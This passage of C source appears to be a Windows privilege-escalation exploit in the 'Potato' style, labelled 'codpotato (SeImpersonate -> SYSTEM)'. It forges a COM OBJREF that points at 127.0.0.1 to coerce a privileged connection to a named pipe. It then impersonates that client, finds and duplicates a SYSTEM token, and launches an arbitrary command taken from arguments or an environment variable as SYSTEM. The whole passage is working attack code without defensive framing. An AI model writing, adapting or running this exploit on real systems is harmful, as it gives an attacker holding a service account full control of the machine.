    if (ImpersonateNamedPipeClient(hPipe)) {
        HANDLE hTok = NULL;
        USHORT tokenType = g_token_objtype;

        if (OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, TRUE, &hTok)) {
            HANDLE hSystem = NULL;

            print_token_user(hTok);
            try_enable_debug(hTok);

            if (!tokenType) tokenType = detect_token_objtype();
            hSystem = find_system_token(tokenType);

            if (hSystem) {
                HANDLE hPrimary = NULL;
                if (DuplicateTokenEx(hSystem, MAXIMUM_ALLOWED, NULL, SecurityImpersonation,
                                     TokenPrimary, &hPrimary)) {
                    if (g_has_cmd_override) {
                        wcsncpy(cmd, g_cmd_override, 16383); cmd[16383] = 0;
                        n = (DWORD)wcslen(cmd);
                    } else {
                        n = GetEnvironmentVariableW(L"CODP_CMD", cmd, 16384);
                        if (n == 0 || n >= 16384) {
                            wcscpy(cmd, L"cmd.exe /c whoami > C:\\Windows\\Temp\\codp_whoami.txt 2>&1");
                            n = (DWORD)wcslen(cmd);
                        }
                    }
                    gplog("[*] spawning as SYSTEM: %ls\n", cmd);
                    RevertToSelf();
                    spawn_as_token(hPrimary, cmd);
                    CloseHandle(hPrimary);
                } else {
                    gplog("[-] DuplicateTokenEx(system) failed err=%lu\n", GetLastError());
                    RevertToSelf();
                }
                CloseHandle(hSystem);
            } else {
                gplog("[-] no SYSTEM token found via handle table\n");
                RevertToSelf();
            }
            CloseHandle(hTok);
        } else {
            gplog("[-] OpenThreadToken failed err=%lu\n", GetLastError());
            RevertToSelf();
        }
    } else {
        gplog("[-] ImpersonateNamedPipeClient failed err=%lu\n", GetLastError());
    }

    CloseHandle(hPipe);
    if (psd) LocalFree(psd);
    if (g_done_event) SetEvent(g_done_event);
    return 0;
}

/* ------------------------------------------------------------------ */
/* OBJREF build / unmarshal                                           */
/* ------------------------------------------------------------------ */
static DWORD rd32(const BYTE* p) { DWORD v; memcpy(&v, p, 4); return v; }
static unsigned short rd16(const BYTE* p) { unsigned short v; memcpy(&v, p, 2); return v; }
static uint64_t rd64(const BYTE* p) { uint64_t v; memcpy(&v, p, 8); return v; }
static void wr32(BYTE* p, DWORD v) { memcpy(p, &v, 4); }
static void wr16(BYTE* p, unsigned short v) { memcpy(p, &v, 2); }
static void wr64(BYTE* p, uint64_t v) { memcpy(p, &v, 8); }

typedef struct {
    uint64_t oxid;
    uint64_t oid;
    BYTE     ipid[16];
} ObjRefParts;

static int parse_objref(const BYTE* b, DWORD len, ObjRefParts* out)
{
    DWORD sig, flags;
    if (len < 24) return 0;
    sig = rd32(b);
    if (sig != OBJREF_SIGNATURE) { gplog("[!] not an OBJREF (sig=0x%lx)\n", (unsigned long)sig); return 0; }
    flags = rd32(b + 4);
    gplog("[*] OBJREF flags=0x%lx\n", (unsigned long)flags);
    if (flags != 1) { gplog("[!] OBJREF is not standard (flags=%lu)\n", (unsigned long)flags); return 0; }
    /* +8: iid(16) -> standard: stdFlags(4) publicRefs(4) oxid(8) oid(8) ipid(16) */
    if (len < 8 + 16 + 4 + 4 + 8 + 8 + 16) return 0;
    out->oxid = rd64(b + 8 + 16 + 8);
    out->oid  = rd64(b + 8 + 16 + 16);
    memcpy(out->ipid, b + 8 + 16 + 24, 16);
    gplog("[*] parsed OBJREF oxid=0x%llx oid=0x%llx\n",
         (unsigned long long)out->oxid, (unsigned long long)out->oid);
    return 1;
}

static DWORD build_objref(const ObjRefParts* p, BYTE* outbuf, DWORD cap)
{
    /* signature(4) flags(4) iid(16)
       stdFlags(4) publicRefs(4) oxid(8) oid(8) ipid(16)
       DSA: numEntries(2) secOffset(2) [tower(2) "127.0.0.1"(utf16) 0 0] [authn(2) authz(2) 0 0] */
    BYTE sb[64];
    BYTE sec[16];
    DWORD n = 8 + 16 + 4 + 4 + 8 + 8 + 16;
    unsigned short sbLen, secLen, numEntries, secOffset;
    DWORD o;

    memset(sb, 0, sizeof(sb));
    memset(sec, 0, sizeof(sec));
    wr16(sb, 7); /* EPM_PROTOCOL_TCP */
    {
        const char* ip = "127.0.0.1";
        DWORD k;
        for (k = 0; k < strlen(ip); k++) wr16(sb + 2 + k * 2, (unsigned short)ip[k]);
        /* two NUL chars after the string (like the C# writer) */
    }
    sbLen = (unsigned short)(2 + 9 * 2 + 4); /* 24 */

    wr16(sec, 0x0a);     /* authn = WINNT */
    wr16(sec + 2, 0xffff); /* authz */
    /* next 4 bytes are already 0 (two NUL chars) */
    secLen = 8;

    numEntries  = (unsigned short)((sbLen + secLen) / 2);
    secOffset   = (unsigned short)(sbLen / 2);

    if (cap < n + 4 + sbLen + secLen) return 0;

    wr32(outbuf, OBJREF_SIGNATURE);
    wr32(outbuf + 4, 1);
    memcpy(outbuf + 8, &kIID_IUnknown, 16);
    wr32(outbuf + 24, 0);     /* stdFlags */
    wr32(outbuf + 28, 1);     /* publicRefs */
    wr64(outbuf + 32, p->oxid);
    wr64(outbuf + 40, p->oid);
    memcpy(outbuf + 48, p->ipid, 16);

    o = 64;
    wr16(outbuf + o, numEntries); o += 2;
    wr16(outbuf + o, secOffset);  o += 2;
    memcpy(outbuf + o, sb, sbLen); o += sbLen;
    memcpy(outbuf + o, sec, secLen); o += secLen;
    return o;
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */
int main(int argc, char** argv)
{
    HRESULT hr;
    OrcbHook hook;
    HANDLE hThread;
    WCHAR cmd[16384];
    DWORD n;

    setvbuf(stdout, NULL, _IONBF, 0);
    AddVectoredExceptionHandler(1, g_veh);

    gplog("=== codpotato (SeImpersonate -> SYSTEM) ===\n");

    /* Command precedence: argv[1..] (joined by spaces)  >  env CODP_CMD  >  default */
    if (argc > 1) {
        int i;
        size_t used = 0;
        g_cmd_override[0] = 0;
        for (i = 1; i < argc && used < 16000; i++) {
            int wlen = MultiByteToWideChar(CP_ACP, 0, argv[i], -1, g_cmd_override + used,
                                           (int)(16383 - used));
            if (wlen <= 0) break;
            used += (size_t)(wlen - 1);
            if (i + 1 < argc && used < 16382) { g_cmd_override[used++] = L' '; g_cmd_override[used] = 0; }
        }
        g_has_cmd_override = (used > 0);
    }

    if (g_has_cmd_override) {
        gplog("[*] command (argv) = %ls\n", g_cmd_override);
        n = (DWORD)wcslen(g_cmd_override);
    } else {
        n = GetEnvironmentVariableW(L"CODP_CMD", cmd, 16384);
        gplog("[*] CODP_CMD = %ls\n", (n && n < 16384) ? cmd : L"(default)");
    }

    hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    gplog("[*] CoInitializeEx -> 0x%lx\n", (unsigned long)hr);

    if (!find_orcb_and_hook(&hook)) {
        gplog("[-] could not locate/hook ORCB; aborting\n");
        return 1;
    }

    g_done_event = CreateEventW(NULL, TRUE, FALSE, NULL);

    g_token_objtype = detect_token_objtype();

    hThread = CreateThread(NULL, 0, pipe_thread, NULL, 0, NULL);
    if (!hThread) { gplog("[-] CreateThread failed\n"); return 1; }
    gplog("[*] pipe thread started\n");

    /* --- get OBJREF of a local object via CoMarshalInterface --- */
    {
        FakeObj fake;
        MemStream* ms;
        HRESULT mhr;
        const DWORD contexts[2] = { MSHCTX_LOCAL, MSHCTX_DIFFERENTMACHINE };
        int ci;
        ObjRefParts parts;
        int got = 0;

        fake.vtbl = &g_fake_vtbl;
        fake.ref = 1;

        for (ci = 0; ci < 2 && !got; ci++) {
            ms = memstream_new();
            if (!ms) break;
            mhr = CoMarshalInterface((LPSTREAM)ms, &kIID_IUnknown, (LPUNKNOWN)&fake,
                                     contexts[ci], NULL, MSHLFLAGS_NORMAL);
            gplog("[*] CoMarshalInterface(ctx=%lu) -> 0x%lx, stream len=%lu\n",
                 (unsigned long)contexts[ci], (unsigned long)mhr, (unsigned long)ms->len);
            if (SUCCEEDED(mhr) && ms->len > 0) {
                hexdump("[*] marshaled objref", ms->buf, ms->len < 96 ? ms->len : 96);
                if (parse_objref(ms->buf, ms->len, &parts)) { got = 1; break; }
            }
        }

        if (!got) {
            gplog("[-] failed to obtain a standard OBJREF; cannot continue\n");
            SetEvent(g_done_event);
            return 1;
        }

        /* --- build our own OBJREF (TCP 127.0.0.1) and unmarshal --- */
        {
            BYTE ob[512];
            DWORD olen = build_objref(&parts, ob, sizeof(ob));
            MemStream* us = memstream_new();
            void* ppv = NULL;
            HRESULT uhr;

            gplog("[*] built objref: %lu bytes\n", (unsigned long)olen);
            if (olen == 0) { gplog("[-] build_objref failed\n"); return 1; }
            hexdump("[*] ours", ob, olen);

            if (us) {
                ULONG written = 0;
                gplog("[*] writing objref into memstream...\n");
                ms_Write((IStream*)us, ob, olen, &written);
                { LARGE_INTEGER li0; li0.QuadPart = 0; ms_Seek((IStream*)us, li0, STREAM_SEEK_SET, NULL); }
                gplog("[*] calling CoUnmarshalInterface ...\n");
                uhr = CoUnmarshalInterface((LPSTREAM)us, &kIID_IUnknown, &ppv);
                gplog("[*] CoUnmarshalInterface -> 0x%lx ppv=%p\n",
                     (unsigned long)uhr, ppv);
                gplog("[*] unmarshal done, waiting for pipe...\n");
            }
        }
    }

    /* wait for the pipe thread to finish the impersonation/spawn */
    gplog("[*] waiting for pipe thread ...\n");
    WaitForSingleObject(g_done_event, 60000);

    if (g_spawned) gplog("[+] SUCCESS: SYSTEM process spawned\n");
    else           gplog("[-] no SYSTEM process spawned\n");

    unhook_orcb(&hook);
    CloseHandle(hThread);
    CoUninitialize();
    return 0;
}
